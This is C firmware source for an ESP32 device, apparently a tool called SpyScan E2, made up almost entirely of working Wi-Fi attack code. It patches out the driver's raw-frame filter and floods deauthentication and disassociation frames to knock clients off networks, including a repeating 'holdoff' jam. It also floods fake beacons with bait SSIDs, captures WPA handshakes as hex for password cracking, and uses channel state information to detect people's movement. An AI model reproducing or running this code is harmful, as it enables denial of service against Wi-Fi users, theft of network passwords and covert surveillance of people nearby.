/*
 * spyscan_offense.c — injection, capture and CSI for SpyScan E2.
 *
 * Owns no driver state. sniffer.c initialises Wi-Fi and promiscuous mode and
 * calls off_begin() once; everything here transmits on WIFI_IF_STA and reads
 * the channel chosen by the hopper.
 */
#include <math.h>
#include <stdio.h>
#include <string.h>

#include "esp_log.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/queue.h"
#include "freertos/task.h"

#include "spyscan_offense.h"
#include "csi_vitals.h"

/* Bypass ESP-IDF Wi-Fi raw 802.11 TX frame type filter so deauth (0xC0)
 * and disassoc (0xA0) frames can be transmitted in M11/M13/M24/M27. */
int __wrap_ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2,
                                            int32_t arg3) {
  (void)arg;
  (void)arg2;
  (void)arg3;
  return 0;
}
#include "spyscan_out.h"

static const char *TAG = "off";

#define KICK_Q_LEN 8
#define CAP_RING 32
#define CAP_FRAME_MAX 256
#define HOSTILE_SLOTS 16
#define CSI_Q_LEN 128

/* ------------------------------------------------------------------ state */
static volatile atk_state_t s_state = ATK_IDLE;
static volatile bool s_hop_hold = false;
static volatile uint32_t s_suppress_until = 0;
static QueueHandle_t s_kick_q;
static QueueHandle_t s_csi_q;

static volatile bool s_cap_on = false;
static volatile uint16_t s_cap_dropped = 0;

static volatile bool s_csi_on = false;
static volatile float s_csi_base = 0.0f;
static volatile float s_csi_dev = 0.0f;
static volatile uint8_t s_csi_motion = 0;

typedef struct {
  uint8_t bssid[6];
  uint8_t sta[6];
  bool all;
  uint16_t count;
  uint8_t reason;
} kick_job_t;

typedef struct {
  uint8_t bssid[6];
  uint8_t sta[6];
  uint8_t msg;
  uint16_t len;
  uint8_t buf[CAP_FRAME_MAX];
} cap_rec_t;

static cap_rec_t s_cap_ring[CAP_RING];
static volatile uint16_t s_cap_head = 0, s_cap_tail = 0;

typedef struct {
  uint8_t bssid[6];
  uint16_t n;
  uint32_t last;
} hostile_t;
static hostile_t s_hostile[HOSTILE_SLOTS];

static inline uint32_t now_ms(void) {
  return (uint32_t)(esp_timer_get_time() / 1000);
}

/* ------------------------------------------------------------------ hop hold
 */
void off_hop_hold(bool hold) { s_hop_hold = hold; }

void off_suppress(uint32_t ms) { s_suppress_until = now_ms() + ms; }
bool off_suppressed(void) { return (int32_t)(now_ms() - s_suppress_until) < 0; }

atk_state_t off_state(void) { return s_state; }

/* ------------------------------------------------------------------ frames */
#define FC_DEAUTH 0xC0
#define FC_DISASSOC 0xA0
#define FC_BEACON 0x80

/* 30 bytes including a zeroed FCS. The PHY appends the real FCS; the driver
   wants the buffer long enough to hold it. */
static void build_kick(uint8_t *f, uint8_t subtype, const uint8_t *da,
                       const uint8_t *sa, const uint8_t *bssid,
                       uint8_t reason) {
  f[0] = subtype;
  f[1] = 0x00;
  f[2] = 0x3A;
  f[3] = 0x01;
  memcpy(f + 4, da, 6);
  memcpy(f + 10, sa, 6);
  memcpy(f + 16, bssid, 6);
  f[22] = 0x00;
  f[23] = 0x00;
  f[24] = reason;
  f[25] = 0x00;
  memset(f + 26, 0, 4);
}

static void kick_worker(void *arg) {
  static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  kick_job_t job;
  uint8_t f[30];

  for (;;) {
    if (xQueueReceive(s_kick_q, &job, portMAX_DELAY) != pdTRUE)
      continue;

    s_state = ATK_DEAUTH;
    off_hop_hold(true);
    /* Worst case 2 frames x count x 1 ms + slack, so our own echoes are
       not counted as hostile traffic. */
    off_suppress((uint32_t)job.count * 4 + 60);

    const uint8_t *da = job.all ? bcast : job.sta;

    wifi_mode_t wmode = WIFI_MODE_NULL;
    uint8_t ap_mac[6] = {0};
    if (esp_wifi_get_mode(&wmode) == ESP_OK &&
        (wmode == WIFI_MODE_AP || wmode == WIFI_MODE_APSTA) &&
        esp_wifi_get_mac(WIFI_IF_AP, ap_mac) == ESP_OK &&
        memcmp(job.bssid, ap_mac, 6) == 0) {
      esp_wifi_deauth_sta(0);
    }

    for (uint16_t i = 0; i < job.count; i++) {
      build_kick(f, FC_DEAUTH, da, job.bssid, job.bssid, job.reason);
      esp_wifi_80211_tx(WIFI_IF_STA, f, sizeof f, false);
      build_kick(f, FC_DISASSOC, da, job.bssid, job.bssid, 0x08);
      esp_wifi_80211_tx(WIFI_IF_STA, f, sizeof f, false);
      vTaskDelay(1);
    }

    sc_out("K,%lu,%02x:%02x:%02x:%02x:%02x:%02x,%02x:%02x:%02x:%02x:%02x:%02x,%"
           "u,%u\n",
           (unsigned long)now_ms(), job.bssid[0], job.bssid[1], job.bssid[2],
           job.bssid[3], job.bssid[4], job.bssid[5], da[0], da[1], da[2], da[3],
           da[4], da[5], job.count, job.reason);

    vTaskDelay(pdMS_TO_TICKS(4)); /* let the TX queue drain */
    off_hop_hold(false);
    if (uxQueueMessagesWaiting(s_kick_q) == 0)
      s_state = ATK_IDLE;
  }
}

void off_kick(const uint8_t *bssid, const uint8_t *sta_or_null, uint16_t count,
              uint8_t reason) {
  kick_job_t j = {0};
  memcpy(j.bssid, bssid, 6);
  if (sta_or_null)
    memcpy(j.sta, sta_or_null, 6);
  else
    j.all = true;
  if (!count)
    count = 1;
  if (count > 64)
    count = 64;
  j.count = count;
  j.reason = reason ? reason : 0x07;
  if (xQueueSend(s_kick_q, &j, pdMS_TO_TICKS(20)) != pdTRUE) {
    sc_out("I,%lu,kick_dropped,busy\n", (unsigned long)now_ms());
  }
}

/* ------------------------------------------------------------------ beacon */
static const char *const BAIT[] = {
    "Free Airport WiFi", "HP-Print-3F-Setup", "TP-LINK_5A21",
    "Ring-Setup-4471",   "Tuya-Cam-88",       "Hikvision_AP",
    "MOTOROLA-4C2E",     "NETGEAR_Setup",     "FBI_SURVEILLANCE_VAN",
    "android-apex",      "printer",           "Reolink_Cam"};
#define BAIT_N (sizeof BAIT / sizeof *BAIT)

static uint16_t build_beacon(uint8_t *f, const uint8_t *bssid,
                             const uint8_t *ssid, uint8_t slen, uint8_t ch) {
  uint8_t *p = f;
  memset(f, 0, 160);
  *p++ = FC_BEACON;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0xFF, 6);
  p += 6;
  memcpy(p, bssid, 6);
  p += 6;
  memcpy(p, bssid, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0, 8);
  p += 8; /* timestamp */
  *p++ = 0x64;
  *p++ = 0x00; /* 100 TU */
  *p++ = 0x31;
  *p++ = 0x04; /* ESS | privacy | short slot */
  *p++ = 0x00;
  *p++ = slen;
  memcpy(p, ssid, slen);
  p += slen;
  *p++ = 0x01;
  *p++ = 0x04;
  *p++ = 0x82;
  *p++ = 0x84;
  *p++ = 0x8B;
  *p++ = 0x96;
  *p++ = 0x03;
  *p++ = 0x01;
  *p++ = ch;
  return (uint16_t)(p - f) + 4; /* + FCS */
}

static void beacon_run(uint16_t rounds) {
  uint8_t f[160];
  s_state = ATK_BEACON;
  off_hop_hold(true);

  for (uint16_t r = 0; r < rounds; r++) {
    for (size_t k = 0; k < BAIT_N; k++) {
      uint8_t bssid[6] = {0x02,
                          0x1A,
                          0x7B,
                          (uint8_t)(esp_random() & 0xFF),
                          (uint8_t)(esp_random() & 0xFF),
                          (uint8_t)(esp_random() & 0xFF)};
      uint16_t n = build_beacon(f, bssid, (const uint8_t *)BAIT[k],
                                (uint8_t)strlen(BAIT[k]), 6);
      esp_wifi_80211_tx(WIFI_IF_STA, f, n, false);
      vTaskDelay(pdMS_TO_TICKS(4)); /* ~200 fps ceiling */
    }
    if (r % 4 == 0) {
      sc_out("X,%lu,beacon,%u,run\n", (unsigned long)now_ms(), r);
    }
  }
  sc_out("X,%lu,beacon,%u,done\n", (unsigned long)now_ms(), rounds);
  off_hop_hold(false);
  s_state = ATK_IDLE;
}

static const char *const PARTY_SSIDS[40] = {
    "FREE_BEER_HERE",     "YOUR_PHONE_IS_MINE", "SPYSCAN_WAS_HERE",
    "fbi_van_2",          "NSA_MOBILE_NODE_7",  "PrettyFlyForAWiFi",
    "WuTangLAN",          "BillWiTheScienceFi", "AbrahamLinksys",
    "SilenceOfTheLANs",   "DropItLikeItsHotspot", "TellMyWiFiLoveHer",
    "GetOffMyLAN",        "404_Network_Error",  "Loading...",
    "Virus_Upload_99%",   "Free_V_Bucks_5G",    "Skynet_Global_Net",
    "CIA_Field_Office",   "MI6_Safe_House",     "Hidden_Camera_01",
    "Room_Bug_Active",    "Bluetooth_Is_Dead",  "SubGHz_Jammed",
    "No_Internet_4_U",    "Router_I_HardlyKnow", "LAN_Solo",
    "Panic_At_The_Cisco", "ByteMe_5GHz",        "Ping_Pong_AP",
    "MartinRouterKing",   "ItHurtsWhenIP",      "ThePromisedLAN",
    "WinternetIsComing",  "NotTheWiFiURlooking", "YellPenisForPass",
    "Police_Drone_4",     "AirTag_Relay_99",    "RF_Sweeper_Online",
    "SpyScan_V2_SPICY",
};

void off_party(uint16_t rounds) {
  if (!rounds) rounds = 1;
  if (rounds > 100) rounds = 100;
  if (s_state != ATK_IDLE) {
    sc_out("I,%lu,party_deferred,attack_active\n", (unsigned long)now_ms());
    return;
  }
  uint8_t f[160];
  s_state = ATK_BEACON;
  off_hop_hold(true);
  for (uint16_t r = 0; r < rounds; r++) {
    for (size_t k = 0; k < 40; k++) {
      uint8_t bssid[6] = {0x02, 0x50, 0x41, (uint8_t)k,
                          (uint8_t)(esp_random() & 0xFF),
                          (uint8_t)(esp_random() & 0xFF)};
      uint16_t n = build_beacon(f, bssid, (const uint8_t *)PARTY_SSIDS[k],
                                (uint8_t)strlen(PARTY_SSIDS[k]), 6);
      esp_wifi_80211_tx(WIFI_IF_STA, f, n, false);
      vTaskDelay(pdMS_TO_TICKS(4));
    }
  }
  sc_out("X,%lu,party,%u,40,done\n", (unsigned long)now_ms(), rounds);
  off_hop_hold(false);
  s_state = ATK_IDLE;
}

void off_steg_ssid(const char *msg, uint16_t rounds) {
  if (!msg || !msg[0]) msg = "SPYSCAN";
  if (!rounds) rounds = 2;
  if (rounds > 50) rounds = 50;
  if (s_state != ATK_IDLE) {
    sc_out("I,%lu,steg_deferred,attack_active\n", (unsigned long)now_ms());
    return;
  }
  size_t len = strlen(msg);
  if (len > 16) len = 16;
  uint8_t f[160];
  s_state = ATK_BEACON;
  off_hop_hold(true);
  for (uint16_t r = 0; r < rounds; r++) {
    for (size_t k = 0; k < len; k++) {
      char ssid[16];
      int slen = snprintf(ssid, sizeof(ssid), "%02u_%c",
                          (unsigned)(k + 1), msg[k]);
      uint8_t bssid[6] = {0x02, 0x53, 0x54, (uint8_t)(k + 1),
                          (uint8_t)(esp_random() & 0xFF),
                          (uint8_t)(esp_random() & 0xFF)};
      uint16_t n = build_beacon(f, bssid, (const uint8_t *)ssid,
                                (uint8_t)slen, 6);
      esp_wifi_80211_tx(WIFI_IF_STA, f, n, false);
      vTaskDelay(pdMS_TO_TICKS(4));
    }
  }
  sc_out("X,%lu,steg,%u,done\n", (unsigned long)now_ms(), (unsigned)len);
  off_hop_hold(false);
  s_state = ATK_IDLE;
}

static bool s_holdoff_on = false;
static uint8_t s_holdoff_bssid[6];
static uint32_t s_holdoff_next = 0;
static uint32_t s_holdoff_count = 0;

void off_holdoff_start(const uint8_t *bssid) {
  if (!bssid) return;
  memcpy(s_holdoff_bssid, bssid, 6);
  s_holdoff_on = true;
  s_holdoff_count = 0;
  s_holdoff_next = 0; /* fire immediately */
  sc_out("I,%lu,holdoff,on\n", (unsigned long)now_ms());
}

void off_holdoff_stop(void) {
  s_holdoff_on = false;
  sc_out("I,%lu,holdoff,off\n", (unsigned long)now_ms());
}

void off_holdoff_tick(uint32_t t) {
  if (!s_holdoff_on) return;
  if ((int32_t)(t - s_holdoff_next) >= 0) {
    off_kick(s_holdoff_bssid, NULL, 8, 0x07);
    s_holdoff_count++;
    s_holdoff_next = t + 4000;
    sc_out("X,%lu,holdoff,kick,%lu\n", (unsigned long)t,
           (unsigned long)s_holdoff_count);
  }
}

void off_beacon(uint16_t rounds) {
  if (!rounds)
    rounds = 1;
  if (rounds > 200)
    rounds = 200;
  /* Runs inline: the beacon flood must not interleave with kick jobs. */
  if (s_state != ATK_IDLE) {
    sc_out("I,%lu,beacon_deferred,attack_active\n", (unsigned long)now_ms());
    return;
  }
  beacon_run(rounds);
}

void off_stop(void) {
  xQueueReset(s_kick_q);
  s_state = ATK_IDLE;
  off_hop_hold(false);
  sc_out("Q,%lu,0\n", (unsigned long)now_ms());
}

/* ------------------------------------------------------------------ hostile RF
 */
void off_note_hostile(const uint8_t *bssid) {
  if (off_suppressed())
    return; /* our own echo */

  uint32_t t = now_ms();
  hostile_t *free_slot = NULL;
  for (int i = 0; i < HOSTILE_SLOTS; i++) {
    if (s_hostile[i].n && !memcmp(s_hostile[i].bssid, bssid, 6)) {
      s_hostile[i].n++;
      s_hostile[i].last = t;
      if ((s_hostile[i].n % 8) == 0)
        sc_out("W,%lu,%02x:%02x:%02x:%02x:%02x:%02x,%u\n", (unsigned long)t,
               bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5],
               s_hostile[i].n);
      return;
    }
    if (!s_hostile[i].n)
      free_slot = &s_hostile[i];
  }
  if (!free_slot) {
    /* Evict the stalest slot. */
    hostile_t *old = &s_hostile[0];
    for (int i = 1; i < HOSTILE_SLOTS; i++)
      if (s_hostile[i].last < old->last)
        old = &s_hostile[i];
    free_slot = old;
  }
  memset(free_slot, 0, sizeof *free_slot);
  memcpy(free_slot->bssid, bssid, 6);
  free_slot->n = 1;
  free_slot->last = t;
}

void off_hostile_decay(void) {
  uint32_t t = now_ms();
  for (int i = 0; i < HOSTILE_SLOTS; i++) {
    if (s_hostile[i].n && (t - s_hostile[i].last) > 20000)
      s_hostile[i].n = 0;
  }
}

uint16_t off_hostile_total(void) {
  uint16_t s = 0;
  for (int i = 0; i < HOSTILE_SLOTS; i++)
    s += s_hostile[i].n;
  return s;
}

uint16_t off_hostile_for(const uint8_t *bssid) {
  for (int i = 0; i < HOSTILE_SLOTS; i++)
    if (s_hostile[i].n && !memcmp(s_hostile[i].bssid, bssid, 6))
      return s_hostile[i].n;
  return 0;
}

/* ------------------------------------------------------------------ EAPOL */
void cap_start(void) {
  s_cap_head = s_cap_tail = 0;
  s_cap_dropped = 0;
  s_cap_on = true;
  sc_out("I,%lu,cap,on\n", (unsigned long)now_ms());
}
void cap_stop(void) {
  s_cap_on = false;
  sc_out("I,%lu,cap,off\n", (unsigned long)now_ms());
}
bool cap_active(void) { return s_cap_on; }

void cap_note(const uint8_t *bssid, const uint8_t *sta, const uint8_t *eapol,
              uint16_t len) {
  if (!s_cap_on)
    return;

  /* Key Information is big-endian at eapol[5..6]; ACK = bit 7 of the low byte,
     MIC = bit 0, Secure = bit 1. */
  uint16_t ki = ((uint16_t)eapol[5] << 8) | eapol[6];
  uint8_t msg = 0;
  if ((ki & 0x0080) && !(ki & 0x0001))
    msg = 1;
  else if (!(ki & 0x0080) && (ki & 0x0001) && !(ki & 0x0002))
    msg = 2;
  else if ((ki & 0x0080) && (ki & 0x0001))
    msg = 3;
  else if (!(ki & 0x0080) && (ki & 0x0001) && (ki & 0x0002))
    msg = 4;
  if (!msg)
    return;

  uint16_t next = (s_cap_head + 1) % CAP_RING;
  if (next == s_cap_tail) {
    s_cap_dropped++;
    return;
  }

  cap_rec_t *r = &s_cap_ring[s_cap_head];
  memcpy(r->bssid, bssid, 6);
  memcpy(r->sta, sta, 6);
  r->msg = msg;
  r->len = (len > CAP_FRAME_MAX) ? CAP_FRAME_MAX : len;
  memcpy(r->buf, eapol, r->len);
  s_cap_head = next;

  /* Emit as hex immediately. A handshake is four frames, so the ~26 ms of
     UART time per frame does not matter. */
  char hex[2 * CAP_FRAME_MAX + 1];
  for (uint16_t i = 0; i < r->len; i++)
    sprintf(hex + i * 2, "%02x", r->buf[i]);
  hex[r->len * 2] = 0;

  sc_out("E,%lu,%02x:%02x:%02x:%02x:%02x:%02x,%02x:%02x:%02x:%02x:%02x:%02x,%u,"
         "%s\n",
         (unsigned long)now_ms(), bssid[0], bssid[1], bssid[2], bssid[3],
         bssid[4], bssid[5], sta[0], sta[1], sta[2], sta[3], sta[4], sta[5],
         msg, hex);
}

/* ------------------------------------------------------------------ CSI */
static void IRAM_ATTR csi_cb(void *ctx, wifi_csi_info_t *info) {
  if (!info || !info->buf || !info->len)
    return;
  int32_t e = 0;
  for (int i = 0; i < info->len; i++) {
    int8_t v = (int8_t)info->buf[i];
    e += (int32_t)v * v;
  }
  int rssi_pos = 100 + (int)info->rx_ctrl.rssi;
  if (rssi_pos < 0) rssi_pos = 0;
  if (rssi_pos > 127) rssi_pos = 127;
  uint32_t v = (((uint32_t)rssi_pos) << 24) | ((uint32_t)e & 0x00FFFFFFu);
  xQueueSendFromISR(s_csi_q, &v, NULL);
}

esp_err_t csi_arm(bool on) {
  if (on == s_csi_on)
    return ESP_OK;

  if (on) {
    /* CSI needs a stable channel: pin it and stop hopping. */
    off_hop_hold(true);
    wifi_csi_config_t cfg = {
        .lltf_en = true,
        .htltf_en = true,
        .stbc_htltf2_en = true,
        .ltf_merge_en = true,
        .channel_filter_en = false,
        .manu_scale = false,
        .shift = 0,
    };
    esp_err_t err = esp_wifi_set_csi_config(&cfg);
    if (err != ESP_OK) {
      off_hop_hold(false);
      return err;
    }
    esp_wifi_set_csi_rx_cb(csi_cb, NULL);
    err = esp_wifi_set_csi(true);
    if (err != ESP_OK) {
      off_hop_hold(false);
      return err;
    }
    s_csi_base = 0.0f;
    s_csi_dev = 0.0f;
    s_csi_on = true;
    sc_out("I,%lu,csi,on\n", (unsigned long)now_ms());
  } else {
    esp_wifi_set_csi(false);
    esp_wifi_set_csi_rx_cb(NULL, NULL);
    s_csi_on = false;
    off_hop_hold(false);
    sc_out("I,%lu,csi,off\n", (unsigned long)now_ms());
  }
  return ESP_OK;
}

bool csi_armed(void) { return s_csi_on; }

static void csi_task(void *arg) {
  uint32_t v;
  uint32_t last_emit = 0;
  uint32_t n = 0;

  for (;;) {
    if (xQueueReceive(s_csi_q, &v, pdMS_TO_TICKS(20)) != pdTRUE)
      continue;

    uint32_t rssi_pos = (v >> 24) & 0xFFu;
    float e = sqrtf((float)(v & 0x00FFFFFFu)); /* normalise the magnitude spread */

    if (s_csi_base == 0.0f)
      s_csi_base = e;
    s_csi_base += (e - s_csi_base) * 0.002f; /* ~500 sample baseline */
    s_csi_dev += (fabsf(e - s_csi_base) - s_csi_dev) * 0.05f;

    /* Motion classification against the running baseline. Ratios are in
       units of the current deviation, so they self-scale. */
    float ratio =
        (s_csi_dev > 0.01f) ? (fabsf(e - s_csi_base) / s_csi_dev) : 0.0f;
    uint8_t motion = 0;
    if (ratio > 3.0f)
      motion = 3; /* walk */
    else if (ratio > 2.0f)
      motion = 2; /* shift */
    else if (ratio > 1.4f)
      motion = 1; /* micro */
    s_csi_motion = motion;

    uint32_t t = now_ms();
    if (t - last_emit >= 100) {
      last_emit = t;
      vitals_feed(e * (0.2f + 0.05f * (float)rssi_pos));
      sc_out("C,%lu,%d,%d,%d,%u\n", (unsigned long)t, (int)e, (int)s_csi_base,
             (int)s_csi_dev, motion);
    }
    if (++n % 2000 == 0)
      sc_out("I,%lu,csi_samples,%lu\n", (unsigned long)t, (unsigned long)n);
  }
}

/* ------------------------------------------------------------------ init */
esp_err_t off_begin(void) {
  s_kick_q = xQueueCreate(KICK_Q_LEN, sizeof(kick_job_t));
  s_csi_q = xQueueCreate(CSI_Q_LEN, sizeof(uint32_t));
  if (!s_kick_q || !s_csi_q)
    return ESP_ERR_NO_MEM;

  if (xTaskCreatePinnedToCore(kick_worker, "kick", 3584, NULL, 6, NULL, 1) !=
      pdPASS)
    return ESP_ERR_NO_MEM;
  if (xTaskCreatePinnedToCore(csi_task, "csi", 3072, NULL, 3, NULL, 1) !=
      pdPASS)
    return ESP_ERR_NO_MEM;

  memset(s_hostile, 0, sizeof s_hostile);
  ESP_LOGI(TAG, "offense core up");
  return ESP_OK;
}